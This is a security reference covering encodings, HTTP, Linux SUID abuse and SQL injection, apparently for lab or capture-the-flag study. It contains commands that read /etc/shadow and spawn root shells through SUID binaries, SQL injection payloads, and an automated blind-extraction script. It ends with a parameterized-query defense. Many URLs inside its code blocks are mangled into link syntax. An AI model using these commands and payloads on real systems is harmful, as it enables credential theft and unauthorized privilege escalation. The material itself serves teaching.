# Systems & Application Security Reference: Data, HTTP, Privilege Escalation & SQL

A foundational reference covering binary data representation, the HTTP/1.1 wire protocol, Linux privilege boundaries and SUID binary abuse, and relational database querying and SQL injection mechanics.

---

## 1. Data Representation, Encodings & Binary Formats

At the hardware and wire level, all text, integers, files, and network packets are sequences of raw bytes (`0x00`–`0xFF`). Interacting with low-level software requires translating cleanly between human-readable encodings and raw binary structures.

### Common Wire & Storage Encodings

| Format | Alphabet / Structure | Mechanics & Identification |
| :--- | :--- | :--- |
| **ASCII / UTF-8** | Printable bytes `0x20`–`0x7E` (`\n` = `0x0a`, `\r` = `0x0d`, `\0` = `0x00`) | Standard text representation; C strings terminate at the first `0x00` null byte. |
| **Hexadecimal (Base16)** | `0`–`9`, `a`–`f` (2 hex chars = 1 byte) | Compact representation of raw bytes, memory addresses, cryptographic hashes, and machine code. |
| **Base64** | `A`–`Z`, `a`–`z`, `0`–`9`, `+`, `/`, padded with `=` to a multiple of 4 chars | Encodes arbitrary binary data into safe printable ASCII (3 raw bytes $\rightarrow$ 4 Base64 chars, ~33% overhead). |
| **URL Encoding (Percent)** | `%XX` hex byte escapes (`%20` = space, `%2F` = `/`, `%0A` = newline) | Escapes reserved delimiters inside URI paths, query strings, and form payloads. |
| **Bitstrings** | `'0'` and `'1'` characters (8 bits = 1 byte) | Represents bitmasks, permission flags, and hardware register fields. |
| **Byte Ordering (Endianness)** | **Little-Endian** (LSB at lowest address) vs. **Big-Endian** (MSB at lowest address) | `0xdeadbeef` stored as `\xef\xbe\xad\xde` on x86-64 hosts vs. `\xde\xad\xbe\xef` in network protocols. |

### Command-Line & Python Byte Conversion Reference

```bash
# Hex <-> Raw Binary
xxd -p input.bin                    # Dump raw file as continuous hex string
xxd -r -p hex.txt output.bin        # Convert hex string back into raw binary bytes
printf '\xde\xad\xbe\xef' > out.bin  # Write exact raw bytes directly to a file

# Base64 <-> Raw Binary
base64 -w 0 input.bin               # Encode binary to single-line Base64 (no line wraps)
base64 -d encoded.txt > output.bin  # Decode Base64 back to raw bytes
```

```python
import base64
import struct
import urllib.parse

raw = b"hello_world"

# Hex & Base64 round-trips
hex_str = raw.hex()                        # '68656c6c6f5f776f726c64'
from_hex = bytes.fromhex(hex_str)
b64_bytes = base64.b64encode(raw)          # b'aGVsbG9fd29ybGQ='
from_b64 = base64.b64decode(b64_bytes)

# Packing / unpacking fixed-width integers ('<' = little-endian, '>' = big-endian)
# Format specifiers: 'B' (1B), 'H' (2B), 'I' (4B), 'Q' (8B)
packed_le = struct.pack("<I", 0xdeadbeef)  # b'\xef\xbe\xad\xde'
unpacked = struct.unpack("<I", packed_le)[0]

# URL percent-encoding / decoding
encoded_url = urllib.parse.quote("path/to/file?a=1&b=2")
```

### Identifying Layered Archives & Magic Bytes
When inspecting unknown binary payloads, check the leading **magic bytes** (`xxd input.bin | head` or `file input.bin`) to determine the container format:
* **Gzip:** `1f 8b` $\rightarrow$ `gzip -dc file.gz`
* **Bzip2:** `42 5a 68` (`BZh`) $\rightarrow$ `bzip2 -dc file.bz2`
* **XZ:** `fd 37 7a 58 5a 00` $\rightarrow$ `xz -dc file.xz`
* **ZIP Archive:** `50 4b 03 04` (`PK..`) $\rightarrow$ `unzip -p file.zip`
* **ELF Executable:** `7f 45 4c 46` (`.ELF`) $\rightarrow$ `readelf -h binary`

---

## 2. HTTP/1.1 Protocol, Web Clients & Session State

**HTTP/1.1** is a plaintext, stateless request-response application protocol layered over TCP. Each message consists of a start line, `Key: Value` headers terminated by CRLF (`\r\n`), a blank separator line (`\r\n\r\n`), and an optional message body.

### Wire Structure of an HTTP Request & Response

```http
POST /api/login HTTP/1.1
Host: app.internal:80
User-Agent: CustomClient/1.0
Cookie: session_id=9f8e7d6c
Content-Type: application/x-www-form-urlencoded
Content-Length: 29

username=alice&password=secret
```

```http
HTTP/1.1 302 Found
Set-Cookie: session_id=1a2b3c4d; Path=/; HttpOnly
Location: /dashboard
Content-Length: 0
```

| HTTP Element | Mechanics & Security Significance |
| :--- | :--- |
| **Request Methods** | `GET` (parameters in URI query `?k=v`), `POST` (parameters in request body), `HEAD` (headers only), `PUT`, `DELETE`. |
| **Status Code Classes** | `2xx` Success (`200 OK`), `3xx` Redirection (`301`/`302` via `Location` header), `4xx` Client Error (`400`, `401`, `403`, `404`), `5xx` Server Error (`500`). |
| **Content-Type** | `application/x-www-form-urlencoded` (`k=v&k2=v2`), `application/json` (`{"k":"v"}`), `multipart/form-data` (file uploads). |
| **Cookies & Sessions** | Because HTTP is stateless, servers issue `Set-Cookie` headers and clients echo `Cookie` headers on subsequent requests to bind requests to an authenticated session. |
| **Virtual Hosting (`Host`)** | Reverse proxies and web servers host multiple domains on one IP address, routing traffic based solely on the client-supplied `Host:` header. |

### Interacting with HTTP Services (`nc`, `curl` & Python `requests`)

#### 1. Raw Socket Requests via Netcat (`nc`)
Bypasses client-side URL normalization and header rewriting to send exact bytes over TCP:
```bash
printf 'GET /admin HTTP/1.1\r\nHost: internal.local\r\nCookie: role=admin\r\nConnection: close\r\n\r\n' | nc 127.0.0.1 80
```

#### 2. Command-Line Requests via `curl`
```bash
# Include response headers (-i), follow 30x redirects (-L), and persist cookies (-c / -b)
curl -i -L -c cookies.txt -b cookies.txt [http://127.0.0.1:80/](http://127.0.0.1:80/)

# Override Host header and User-Agent without editing /etc/hosts
curl -H "Host: internal.local" -A "CustomAgent/1.0" [http://127.0.0.1:80/](http://127.0.0.1:80/)

# Submit URL-encoded form data vs. JSON body
curl -X POST -d "username=alice&password=secret" [http://127.0.0.1:80/login](http://127.0.0.1:80/login)
curl -X POST -H "Content-Type: application/json" -d '{"role":"admin"}' [http://127.0.0.1:80/api](http://127.0.0.1:80/api)
```

#### 3. Stateful Automation via Python `requests`
```python
import requests

# Session() persists Set-Cookie headers automatically across requests
s = requests.Session()

# Custom headers, query parameters, and manual redirect inspection
r1 = s.get(
    "[http://127.0.0.1:80/step1](http://127.0.0.1:80/step1)",
    headers={"Host": "internal.local", "X-Custom-Header": "value"},
    params={"token": "alpha"},
    allow_redirects=False,
)

# Form-encoded POST vs. JSON POST
r2 = s.post("[http://127.0.0.1:80/login](http://127.0.0.1:80/login)", data={"username": "alice", "password": "secret"})
r3 = s.post("[http://127.0.0.1:80/api](http://127.0.0.1:80/api)", json={"action": "read", "id": 1})

print(r3.status_code, r3.text)
```

---

## 3. Linux Privilege Boundaries & SUID Binary Misuse

Linux enforces discretionary access control using per-process credentials stored in the kernel:
* **Real UID (`ruid`):** The user identity that launched the process.
* **Effective UID (`euid`):** The user identity checked by the kernel for filesystem permissions, privileged ports, and signal delivery.

### How Setuid (`SUID`) Binaries Elevate Privileges
When an executable file has the **setuid permission bit** set (`04000`, displayed as `-rwsr-xr-x`), executing it via `execve()` sets the new process's **`euid` to the file owner's UID** (commonly `root`, UID `0`) while leaving `ruid` unchanged. If a `root`-owned SUID binary exposes file-read, file-write, or command-execution features, an unprivileged user can leverage those features with `root` filesystem access.

```bash
# Audit the filesystem for all SUID executables
find / -perm -4000 -type f 2>/dev/null

# Verify current real vs. effective user identity
id
```

### Common SUID Abuse Patterns (GTFOBins)

| Capability | Example Binaries | Mechanism | Example Command |
| :--- | :--- | :--- | :--- |
| **Arbitrary File Read** | `cat`, `less`, `more`, `head`, `tail`, `nl`, `tac`, `rev`, `xxd`, `od`, `strings` | Opens restricted files (`0400 root:root`) using `euid = 0` and writes contents to `stdout`. | `/usr/bin/xxd /etc/shadow \| xxd -r` |
| **Text Filtering & Parsing** | `grep`, `sed`, `awk`, `cut`, `sort`, `uniq`, `diff` | Processes restricted files line-by-line via pattern matching or field extraction. | `/usr/bin/awk '{print}' /etc/shadow` |
| **Archive & Compression** | `tar`, `zip`, `gzip`, `bzip2`, `xz`, `cpio`, `ar` | Packages restricted files to `stdout` or extracts them into a user-writable directory. | `/usr/bin/tar -cf - /etc/shadow \| tar -xOf -` |
| **Shell Escapes in Editors** | `vim`, `nano`, `emacs`, `man`, `less` | Invokes subcommands or shell escapes while retaining `euid = 0`. | `/usr/bin/vim -c ':!/bin/sh -p'` |
| **Scripting & Compilers** | `python3`, `perl`, `ruby`, `bash`, `sh`, `php`, `lua`, `gcc` | Executes arbitrary code or compiler diagnostics with elevated `euid`. | `/usr/bin/python3 -c 'print(open("/etc/shadow").read())'` |
| **Arbitrary File Write** | `cp`, `mv`, `dd`, `install`, `rsync`, `tee` | Copies restricted files to readable locations or overwrites `/etc/passwd` / `/etc/sudoers`. | `/usr/bin/dd if=/etc/shadow of=/tmp/out` |
| **Command Execution Wrappers** | `env`, `find`, `xargs`, `time`, `watch`, `nice`, `strace`, `ltrace` | Spawns a child process that inherits the parent's `euid = 0`. | `/usr/bin/find . -exec /bin/sh -p \; -quit` |

### Critical Security Rules for SUID Execution
1. **Shell Privilege Dropping (`-p` Flag):** Modern `/bin/sh` and `/bin/bash` reset `euid = ruid` upon startup whenever `euid != ruid` unless explicitly passed **`-p`** (`/bin/sh -p` or `/bin/bash -p`).
2. **Environment Sanitization (`LD_PRELOAD` & `PATH`):** When `euid != ruid`, the dynamic linker (`ld.so`) sets `AT_SECURE` and ignores `LD_PRELOAD` and `LD_LIBRARY_PATH`. However, if an SUID binary invokes `system("cmd")` or `execvp("cmd", ...)` without an absolute path, an attacker can hijack `$PATH` by placing a malicious script earlier in `$PATH`.

---

## 4. Relational Databases & SQL Injection

Relational database management systems (SQLite, PostgreSQL, MySQL) store structured records in tables queried via **SQL**. **SQL Injection (SQLi)** occurs when untrusted user input is interpolated directly into a SQL query string rather than bound via parameterized placeholders, allowing the input to break out of data context into SQL syntax.

### Essential SQL Query Structure

```sql
-- Enumerate table definitions (SQLite metadata catalog)
SELECT name, sql FROM sqlite_master WHERE type = 'table';

-- Filter, pattern-match, sort, and paginate rows
SELECT id, username, role FROM users
WHERE active = 1 AND username LIKE 'admin%'
ORDER BY id DESC
LIMIT 10 OFFSET 0;

-- Join related records across normalized tables
SELECT users.username, credentials.api_key
FROM users
INNER JOIN credentials ON users.id = credentials.user_id
WHERE users.role = 'admin';
```

### SQL Injection Mechanics & Exploitation Classes

Consider a server constructing a query via string concatenation:
```python
query = f"SELECT * FROM users WHERE username = '{user_input}' AND password = '{pass_input}'"
```

| Technique | Objective | Payload Example | Resulting Query Behavior |
| :--- | :--- | :--- | :--- |
| **Tautology Auth Bypass** | Force the `WHERE` predicate to evaluate `TRUE` | `admin' OR 1=1 -- ` | `WHERE username = 'admin' OR 1=1 -- '` returns the first table row (often `admin`). |
| **Comment Truncation** | Comment out trailing password or status checks | `admin' -- ` (SQLite/Postgres) or `admin'#` (MySQL) | Discards `AND password = '...'` from the query parser. |
| **`UNION` Query Extraction** | Append rows from arbitrary tables into the result set | `' UNION SELECT 1, api_key, 3 FROM credentials -- ` | Appends sensitive columns directly to the application's normal output. |
| **Boolean-Based Blind** | Extract data one character at a time using true/false app behavior | `admin' AND SUBSTR(password, 1, 1) = 's' -- ` | Distinguishes `TRUE` vs. `FALSE` predicates via HTTP response differences. |
| **Time-Based Blind** | Extract data via intentional execution delays when responses are uniform | `admin' AND IF(SUBSTR(password,1,1)='s', SLEEP(2), 0) -- ` | Measures response latency (`>= 2s`) to confirm each character. |

### `UNION SELECT` Structural Requirements
For a `UNION` injection to execute without a database syntax error:
1. **Equal Column Count:** Both `SELECT` statements must project the **exact same number of columns**. Probe column count incrementally using `ORDER BY N --` until an error occurs, or `UNION SELECT NULL, NULL, ... --`.
2. **Compatible Column Types:** Each column in the injected `SELECT` must be type-compatible with the corresponding column in the original query (use `NULL` or string/integer literals as placeholders for unused columns).

### Automated Boolean Blind Extraction Pattern

```python
import string
import requests

URL = "[http://127.0.0.1:80/login](http://127.0.0.1:80/login)"
CHARSET = string.ascii_letters + string.digits + "{}_-!@#$%"
secret = ""

while not secret.endswith("}"):
    for ch in CHARSET:
        pos = len(secret) + 1  # SQL SUBSTR() uses 1-based indexing
        payload = f"admin' AND SUBSTR((SELECT secret FROM secrets LIMIT 1), {pos}, 1) = '{ch}' -- "
        resp = requests.post(URL, data={"username": payload, "password": "x"})

        if "Login successful" in resp.text:
            secret += ch
            print(f"[+] Extracted: {secret}")
            break
```

### Defense: Parameterized Queries (Prepared Statements)
Always separate SQL structure from user data using driver-level parameter binding so input is never parsed as SQL tokens:

```python
# Safe parameterized execution (sqlite3 / psycopg / mysql-connector)
cursor.execute(
    "SELECT id, role FROM users WHERE username = ? AND password_hash = ?",
    (user_input, password_hash),
)
```
